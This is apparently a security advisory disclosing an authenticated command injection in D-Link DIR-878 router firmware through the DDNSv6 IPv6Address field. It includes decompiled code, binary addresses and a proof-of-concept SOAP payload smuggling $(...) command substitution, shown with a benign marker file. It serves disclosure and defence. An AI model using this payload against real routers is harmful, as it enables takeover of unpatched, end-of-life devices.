# D-Link DIR-878 Authenticated OS Command Injection in DDNSv6 Settings (`IPv6Address`)

## Overview

| Field | Details |
| --- | --- |
| **CVE ID** | Pending assignment |
| **Vendor** | D-Link |
| **Product** | DIR-878 Wireless AC1900 MU-MIMO Gigabit Router |
| **Hardware Target** | Revision A1 (per firmware `sbin/config.sh` build configuration) |
| **Affected Firmware** | `V1.20B05` and `V1.30B08.4b_HOTFIX` (latest archived A1 firmware release; still affected) |
| **Product Lifecycle Status** | End-of-Life / End-of-Support (US/CA EOS: 2021-01-31; Global EOS: 2024-03-29 per D-Link SIRT and [SAP10475](https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10475)) |
| **Weakness Type** | CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection') |
| **Authentication Required** | Yes — valid HNAP administrator session (`PR:H`) |
| **Vulnerable Entry** | `POST /HNAP1/`, SOAP action `SetDynamicDNSIPv6Settings`, parameter `DynamicDNSIPv6List/DDNSIPv6Info/IPv6Address` |
| **Execution Sink** | `/bin/rc` -> `start_DDNS_ipv6()` -> `sprintf(..., "inadyn ... -a %s ...", ...)` -> `system()` |
| **Proposed CVSS v3.1** | `7.2 (High)` — `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` (provisional) |
| **Discoverer** | Yishuo Wang |
| **Discovery Date** | 2026-11-10 |

---

## Summary

An authenticated OS command injection vulnerability exists in D-Link DIR-878 A1 router firmware `V1.20B05` and `V1.30B08.4b_HOTFIX` (the newest firmware package available in D-Link's official US legacy firmware archive, release notes dated October 13, 2022).

The authenticated HNAP action `SetDynamicDNSIPv6Settings` accepts arbitrary shell metacharacters (such as `$()` command substitution) inside the `IPv6Address` field without validating that the value is a syntactic IPv6 address. The handler serializes the input into a `DDNSv6_<index>` NVRAM entry and triggers `restart_ddns_ipv4`. When a configured IPv4 DDNS update succeeds, the vendor `inadyn` client executes its hardcoded callback `/bin/rc upadte_DDNS_ipv6` (literal firmware spelling), invoking `start_DDNS_ipv6()` in `/bin/rc`. That function reads `DDNSv6_<index>`, extracts the stored `IPv6Address` field, interpolates it directly into an `inadyn ... -a <IPv6Address> ... &` shell command string, and passes the string to `system()`, resulting in arbitrary OS command execution with DDNS service privileges.

Although the release notes for `V1.30B08.4b_HOTFIX` mention fixing an HNAP command injection issue, both static binary decompilation and dynamic emulation confirm that this DDNSv6 `IPv6Address` -> `start_DDNS_ipv6()` -> `system()` execution path remains completely unpatched.

---

## Affected Firmware Artifacts (SHA-256)

### 1. Firmware `V1.20B05`

`sbin/config.sh` declares `CONFIG_CUSTOM_SW_EX_VERSION="V1.20"`, `CONFIG_CUSTOM_SW_IN_VERSION="B05"`, and `CONFIG_CUSTOM_HW_VERSION="A1"`.

```text
DIR_878_FW120B05_decode.BIN (11,188,937 bytes)
c9fa1865dea9a14d7f8335afc0cdedbc37ef0e476a72a42d08d18aa3f828e35f

bin/prog.cgi
e2bfcdec07a6ef5c5367180e2d8fe85dc6b6fbf28757b279272e9e7a5a48f880

bin/rc
028e512cebf4ce97d80c7ba9045b42d1a508c08b845610195a1c9e38189fca51

sbin/inadyn
86b512d84f4015751d496f64034ee769dca8e1817401d6625e90dd35a25137e0
```

### 2. Firmware `V1.30B08.4b_HOTFIX` (Latest Official Archived Package)

Official archive URL: `https://legacyfiles.us.dlink.com/DIR-878/REVA/Firmware/DIR-878_REVA_FIRMWARE_v1.30B08.4b_HOTFIX.zip` (Release notes: `v1.30B08 Hotfix_04`, dated October 13, 2022; `sbin/config.sh` declares `V1.30` / `B08` / `A1`).

```text
DIR-878_REVA_FIRMWARE_v1.30B08.4b_HOTFIX.zip
6275ded12f756926b48035e21817a87ffeaf202f93cdfb8a3f5bda9786dd335a

unpacked/firmware.decrypted.bin
f009cfa66bcd2d4d065d32f11e1194b0f87b322a203939bd3fc85cbf8a900bfb

bin/prog.cgi
7f7954cf9cbacbfde85f8d08484b6c659de5b66c43af775bae3e35a3f5f0e5f8

bin/rc
5aea08015a587fb00c0e06119d8c7b5c8e18b87c7fb47c17af4ec5be2035025d

sbin/inadyn
e39df00b2d2c99d02d4bb714ee76fcd5808edf92f93459556a07d6e4ff0a9f93
```

---

## Root Cause and Code Analysis

### End-to-End Source-to-Sink Dataflow

```text
Authenticated HNAP POST /HNAP1/ (SetDynamicDNSIPv6Settings)
  -> prog.cgi reads DynamicDNSIPv6List/DDNSIPv6Info/IPv6Address without IPv6 or shell filtering
  -> nvram_safe_set("DDNSv6_0", "1;<IPv6Address>;<Hostname>")
  -> serviceApply(1, 0x24) -> notify_rc("restart_ddns_ipv4")
  -> rc:start_DDNS_ipv4 launches vendor inadyn with hardcoded callback: -e "/bin/rc upadte_DDNS_ipv6"
  -> IPv4 DDNS update succeeds ("good")
  -> inadyn invokes /bin/rc upadte_DDNS_ipv6 -> rc:start_DDNS_ipv6()
  -> reads DDNSv6_0, splits on ';', takes second field (<IPv6Address>)
  -> sprintf(cmd, "... inadyn ... -a %s -l debug -n &", ipv6_addr)
  -> system(cmd) -> /bin/sh evaluates $(...) command substitution
```

### Binary Address Map Across Versions

| Stage | `V1.20B05` Address / Function | `V1.30B08.4b_HOTFIX` Address / Function | Behavior |
| --- | --- | --- | --- |
| HNAP handler | `prog.cgi:sub_45287C` | `prog.cgi:FUN_00454c9c` (`0x454c9c`) | Handles `SetDynamicDNSIPv6Settings` |
| Input read | `0x452a20` | `0x454e24` | Reads `.../DDNSIPv6Info/IPv6Address` |
| Serialization & NVRAM write | `0x452b28`, `0x452b50` | `0x454f48` (`sprintf`), `0x454f70` (`nvram_safe_set`) | Formats `1;<IPv6Address>;<Hostname>` and stores `DDNSv6_<index>` |
| Service notification | `0x452bc4` -> `serviceApply` (`0x42c2c8`) | `0x454ff4` -> `serviceApply` (`0x42cfc8`) | Action `0x24` dispatches `restart_ddns_ipv4` |
| IPv4 DDNS launcher | `rc:start_DDNS_ipv4` (`0x44a9e4`) | `rc:start_DDNS_ipv4` (`0x44d080`) | Starts `inadyn` with `-e "/bin/rc upadte_DDNS_ipv6"` |
| IPv6 DDNS handler | `rc:start_DDNS_ipv6` (`0x44b3fc`) | `rc:start_DDNS_ipv6` (`0x44da98`) | Reads `DDNSv6_<index>` and splits on `;` |
| Command construction | `0x44bb44` | `0x44e1e0` | Formats `inadyn ... -a %s ... &` |
| Command execution | `0x44bb64` (`system`) | `0x44e200` (`system`) | Executes unescaped shell command |

### Decompiled Code (`V1.30B08.4b_HOTFIX`)

1. **`prog.cgi:FUN_00454c9c` (`0x454c9c`) stores unvalidated `IPv6Address` in `DDNSv6_<index>`:**

```c
snprintf(acStack_48c, 0x80, "DDNSv6_%d", local_6e0);
__s1 = (char *)webGetVarString(param_1,
    "/SetDynamicDNSIPv6Settings/DynamicDNSIPv6List/DDNSIPv6Info/Status");
puVar1 = (undefined *)webGetVarString(param_1,
    "/SetDynamicDNSIPv6Settings/DynamicDNSIPv6List/DDNSIPv6Info/IPv6Address");
puVar2 = (undefined *)webGetVarString(param_1,
    "/SetDynamicDNSIPv6Settings/DynamicDNSIPv6List/DDNSIPv6Info/Hostname");
/* Status "Enabled" is mapped to "1" in puVar4; no IPv6 or metacharacter check on puVar1 */
sprintf(acStack_40c, "%s;%s;%s", puVar4, puVar1, puVar2);
nvram_safe_set(acStack_48c, acStack_40c);
...
serviceApply(1, 0x24); /* case 0x24 -> notify_rc("restart_ddns_ipv4") */
```

2. **`rc:start_DDNS_ipv4` (`0x44d080`) registers the hardcoded IPv6 callback on the IPv4 DDNS client:**

```c
sprintf(acStack_20c,
    "%s -f /var/%s.conf -P /var/run/%s.pid --cache-dir=/var/cache -e \"/bin/rc upadte_DDNS_ipv6\" -l debug -n &",
    local_48c, local_4c, local_4c);
twsystem(acStack_20c, 1);
```

3. **`rc:start_DDNS_ipv6` (`0x44da98`) interpolates the second `;`-delimited field into `system()`:**

```c
sprintf(acStack_588, "DDNSv6_%d", local_760);
pcVar5 = (char *)nvram_safe_get(acStack_588);
strcpy(acStack_408, pcVar5);
iVar7 = TW_split_rules(acStack_408, &local_5e8, &DAT_0047540c); /* delimiter ";" */
...
pcVar5 = local_5e4; /* 2nd field: attacker-controlled IPv6Address */
...
sprintf(acStack_508,
    "%s -f /var/%s.conf -P /var/run/%s.pid --cache-dir=/var/cache-%s -a %s -l debug -n &",
    local_728, acStack_5c8, acStack_5c8, acStack_5c8, pcVar5);
system(acStack_508);
```

Because `;` is used by `TW_split_rules` as the NVRAM record delimiter, literal semicolons split the field, whereas `$()` or backtick command substitution passes intact into `system()` and is evaluated by `/bin/sh`.

---

## Reproduction and Verification Evidence

Validation was performed in a local QEMU firmware-emulation environment running the unmodified vendor `prog.cgi`, `rc`, `inadyn`, and `libnotifyrc.so` binaries (verified by SHA-256), with NVRAM and platform notification shims adapting hardware startup interfaces. Exploitation requires valid HNAP administrator authentication (`uid` cookie and `HNAP_AUTH` header) and a reachable IPv4 DDNS server returning a successful update (`good`).

### Benign Marker SOAP Payload (`POST /HNAP1/`)

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <SetDynamicDNSIPv6Settings xmlns="http://purenetworks.com/HNAP1/">
      <DynamicDNSIPv6List>
        <DDNSIPv6Info>
          <Status>Enabled</Status>
          <IPv6Address>2001:db8::1$(echo DIR878_RCE&gt;/tmp/ddnsv6_rce_marker)</IPv6Address>
          <Hostname>ddnsv6-lab.invalid</Hostname>
        </DDNSIPv6Info>
      </DynamicDNSIPv6List>
    </SetDynamicDNSIPv6Settings>
  </soap:Body>
</soap:Envelope>
```

### Observed `system()` Command Trace (`V1.20B05`)

```text
pid=576 command=inadyn -f /var/inadyn0.conf -P /var/run/inadyn0.pid --cache-dir=/var/cache-inadyn0 -a 2001:db8::1$(echo DIR878_RCE>/tmp/ddnsv6_rce_marker) -l debug -n &
```

In the automated HNAP-to-DDNS callback verification on `V1.20B05`, the controlled DDNS server received `GET /update?hostname=ddnsv6-poc.invalid`, triggered the IPv6 callback, and returned marker output `DIR878_EXACT_OK`.

### Observed Callback Log and Marker Verification (`V1.30B08.4b_HOTFIX`)

Excerpt from `/var/log/rc.log` emitted by unmodified vendor `inadyn` and `rc` binaries after `SetDynamicDNSIPv6Settings`:

```text
[rehost-dispatch] udp rc_service=restart_ddns_ipv4
inadyn[7018]: Update forced for alias ddnsv6-poc.invalid, new IP# 10.0.2.15
inadyn[7018]: Sending alias table update to DDNS server: GET /update?hostname=ddnsv6-poc.invalid HTTP/1.0
rc: upadte_DDNS_ipv6
```

Independent guest verification of the created marker file on `V1.30B08.4b_HOTFIX`:

```text
DIR878-QEMU# /bin/cat /tmp/dir878_130b08_marker
DIR878_130B08_OK
```

---

## Distinction from Related DIR-878 CVEs

This vulnerability has an independent root cause, data store, and execution sink from previously published DIR-878 vulnerabilities:

| CVE ID | Published Vulnerability | Technical Distinction of This Finding |
| --- | --- | --- |
| **CVE-2026-90692** | Stack-based buffer overflow in `prog.cgi` `SetDynamicDNSIPv6Settings` handler (`sprintf` into fixed stack buffer) | **Different weakness class (CWE-78 vs. CWE-121) and different binary/sink.** This vulnerability executes in `/bin/rc` (`start_DDNS_ipv6` -> `system()`) with a short, well-within-bounds payload (e.g., 55 bytes) that neither overflows `prog.cgi` nor corrupts memory. Enforcing buffer bounds in `prog.cgi` does not remediate shell interpretation in `rc`. |
| **CVE-2025-60672** | OS command injection in IPv4 DDNS settings (`SetDynamicDNSSettings` via `ServerAddress` / `Hostname`) | **Different HNAP action, parameter, NVRAM key, and sink function.** `CVE-2025-60672` injects through IPv4 DDNS fields used in `start_DDNS_ipv4()`. In contrast, this finding uses completely benign IPv4 DDNS parameters and injects exclusively via `SetDynamicDNSIPv6Settings` -> `IPv6Address` -> `DDNSv6_<index>` -> `start_DDNS_ipv6()`. Patching IPv4 field sanitization leaves `start_DDNS_ipv6()` vulnerable. |

---

## Remediation and Mitigation

- **Product EOL Status:** D-Link designates the DIR-878 as End-of-Life / End-of-Support (US/CA EOS: 2021-01-31; Global EOS: 2024-03-29 per D-Link SIRT correspondence and [SAP10475](https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10475)) and no longer develops firmware updates for this model. Users should retire and replace EOL hardware with actively supported devices.
- **Workarounds if Replacement is Delayed:** Restrict router management interface (HTTP/HTTPS/HNAP) access strictly to trusted local administrative hosts, ensure WAN management is disabled, use strong unique administrator credentials, and disable DDNS if not required.
- **Code-Level Fix (for reference):** Validate `IPv6Address` strictly with `inet_pton(AF_INET6, ...)` before saving to NVRAM and again before consumption, and invoke `inadyn` via `execve()` argument arrays rather than `system()` shell strings.

---

## Disclosure and Coordination Timeline

- **2026-11-10:** Vulnerability discovered and reproduced on DIR-878 A1 firmware `V1.20B05`.
- **2026-11-11:** Sent initial private vulnerability report and reproduction evidence (`V1.20B05`) to D-Link SIRT (`security@dlink.com`).
- **2026-11-13:** D-Link US/CA SIRT replied (without assigning a case ID), citing [SAP10475](https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10475) and confirming End of Support (US/CA: `2021-01-31`; Globally: `2024-03-29`), recommending product retirement/replacement, and noting that later firmware existed on `legacy.us.dlink.com`.
- **2026-11-16:** Verified statically and dynamically that the newest archived firmware package (`DIR-878_REVA_FIRMWARE_v1.30B08.4b_HOTFIX.zip`, dated `2022-10-13`) remains vulnerable, and replied to D-Link US/CA SIRT requesting clarification on overlap and CVE coordination disposition. No further response received from D-Link after more than three weeks.
- **2026-11-25:** Submitted the updated report (`V1.20B05` and `V1.30B08.4b_HOTFIX`) and vendor correspondence summary to TWCERT/CC (`cve@cert.org.tw`) for coordination and CVE evaluation.
- **2026-12-04:** TWCERT/CC replied stating that under its vulnerability handling policy it does not accept reports concerning products that have reached End of Support, closed the case, and did not assign a CVE ID.
- **2026-12-09:** Published this technical advisory to support transparent EOL risk tracking and a CVE ID request via MITRE CNA-LR.
